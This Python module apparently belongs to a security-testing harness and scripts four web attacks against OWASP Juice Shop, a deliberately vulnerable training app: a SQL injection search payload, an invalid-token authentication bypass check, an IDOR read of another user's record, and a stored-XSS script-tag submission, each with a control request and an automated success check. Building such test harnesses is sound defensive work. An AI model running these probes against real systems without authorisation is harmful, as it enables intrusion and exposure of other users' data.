"""Four scripted D6 HTTP attacks with differential, deterministic checks.

Candidate paths follow OWASP Juice Shop's public API. They are placeholders
until D5 freezes the real container. Success/failure is decided by comparing a
control response with the probe (or by an explicit reflected-marker test), so no
hand-tuned absolute count or LLM judgement is involved.
"""
from __future__ import annotations

import json
import urllib.parse

from .spec import AttackContext, AttackEvidence, AttackSpec, HttpRequest

SQLI_PAYLOAD = "'))--"
XSS_MARKER = "D6_XSS_MARKER"


def _json_list(body: str):
    try:
        data = json.loads(body)
    except (TypeError, ValueError):
        return None
    if isinstance(data, dict):
        data = data.get("data")
    return data if isinstance(data, list) else None


def _json_email(body: str):
    try:
        data = json.loads(body)
    except (TypeError, ValueError):
        return None
    if isinstance(data, dict):
        data = data.get("data", data)
    if isinstance(data, list) and data:
        data = data[0]
    if isinstance(data, dict):
        email = data.get("email")
        return email if isinstance(email, str) else None
    return None


def _build_sqli(ctx: AttackContext):
    payload = ctx.param("sqli_payload", SQLI_PAYLOAD)
    return [
        HttpRequest("GET", ctx.url("/rest/products/search?q=zzzz_no_match"),
                    label="control"),
        HttpRequest("GET", ctx.url(
            "/rest/products/search?q=" + urllib.parse.quote(payload)),
            label="probe"),
    ]


def _eval_sqli(responses, ctx: AttackContext) -> AttackEvidence:
    control, probe = responses[0], responses[-1]
    control_rows = _json_list(control.body)
    probe_rows = _json_list(probe.body)
    if control_rows is None or probe_rows is None:
        return AttackEvidence(
            False, "response is not a parseable product list",
            {"control_status": control.status, "probe_status": probe.status})
    ok = probe.status == 200 and len(probe_rows) > len(control_rows)
    return AttackEvidence(
        ok,
        f"control_rows={len(control_rows)} probe_rows={len(probe_rows)}",
        {"control_rows": len(control_rows), "probe_rows": len(probe_rows)})


def _build_broken_auth(ctx: AttackContext):
    return [
        HttpRequest("GET", ctx.url("/rest/user/whoami"), label="control"),
        HttpRequest("GET", ctx.url("/rest/user/whoami"),
                    headers={"Authorization": "Bearer d6-invalid-token"},
                    label="probe"),
    ]


def _eval_broken_auth(responses, ctx: AttackContext) -> AttackEvidence:
    control, probe = responses[0], responses[-1]
    control_denies = control.status in (401, 403)
    probe_email = _json_email(probe.body) if probe.status == 200 else None
    ok = control_denies and bool(probe_email)
    return AttackEvidence(
        ok,
        f"control_status={control.status} probe_status={probe.status} "
        f"probe_email={'yes' if probe_email else 'no'}",
        {"control_status": control.status, "probe_status": probe.status,
         "probe_email": bool(probe_email)})


def _build_idor(ctx: AttackContext):
    token = ctx.param("idor_token")
    own = ctx.param("idor_own_user_id", "1")
    target = ctx.param("idor_target_user_id", "2")
    auth = {"Authorization": f"Bearer {token}"}
    return [
        HttpRequest("GET", ctx.url(f"/api/Users/{target}"),
                    headers=auth, label="probe"),
        HttpRequest("GET", ctx.url(f"/api/Users/{own}"),
                    headers=auth, label="control"),
    ]


def _eval_idor(responses, ctx: AttackContext) -> AttackEvidence:
    probe, control = responses
    probe_email = _json_email(probe.body) if probe.status == 200 else None
    control_email = _json_email(control.body) if control.status == 200 else None
    ok = bool(probe_email) and probe_email != control_email
    return AttackEvidence(
        ok,
        f"probe_status={probe.status} control_status={control.status} "
        f"other_user_data={'yes' if ok else 'no'}",
        {"probe_status": probe.status, "control_status": control.status,
         "other_user_data": ok})


def _build_xss(ctx: AttackContext):
    product = ctx.param("xss_product_id", "1")
    marker = ctx.param("xss_marker", XSS_MARKER)
    payload = f"<script>{marker}</script>"
    return [
        HttpRequest("POST", ctx.url(f"/api/Products/{product}/reviews"),
                    headers={"Content-Type": "application/json"},
                    body=json.dumps({"message": payload}), label="submit"),
        HttpRequest("GET", ctx.url(f"/rest/products/{product}/reviews"),
                    label="verify"),
    ]


def _eval_xss(responses, ctx: AttackContext) -> AttackEvidence:
    submit, verify = responses
    marker = ctx.param("xss_marker", XSS_MARKER)
    raw = f"<script>{marker}</script>"
    reflected = raw in verify.body
    ok = submit.status in (200, 201) and reflected
    return AttackEvidence(
        ok,
        f"submit_status={submit.status} raw_payload="
        f"{'present' if reflected else 'absent'}",
        {"submit_status": submit.status, "reflected_unescaped": reflected})


def build_attacks() -> tuple[AttackSpec, ...]:
    return (
        AttackSpec("sqli-product-search", "sql_injection",
                   frozenset({"api_discovered"}), _build_sqli, _eval_sqli),
        AttackSpec("broken-auth-whoami", "broken_authentication",
                   frozenset({"application_discovered"}), _build_broken_auth,
                   _eval_broken_auth),
        AttackSpec("idor-user-object", "idor",
                   frozenset({"api_discovered"}), _build_idor, _eval_idor),
        AttackSpec("xss-product-review", "xss",
                   frozenset({"application_discovered"}), _build_xss,
                   _eval_xss),
    )
